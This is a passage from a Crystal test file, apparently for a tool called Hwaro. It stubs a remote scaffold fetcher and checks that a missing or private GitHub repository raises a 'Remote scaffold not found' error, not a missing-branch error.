  private def fetch_revision(owner : String, repo : String, ref : String) : String?
    ref.empty? ? MAIN_REVISION : nil
  end

  private def fetch_default_branch(owner : String, repo : String) : String
    raise Hwaro::HwaroError.new(code: Hwaro::Errors::HWARO_E_NETWORK, message: "Remote scaffold not found: #{owner}/#{repo}")
  end
end

describe "Remote scaffold branch resolution" do
  it "reports a missing/private repository rather than a missing branch" do
    expect_raises(Hwaro::HwaroError, /Remote scaffold not found/) do
      with_captured_log { MissingRepoRemote.new("https://github.com/o/private/tree/main/site") }
    end
  end
end
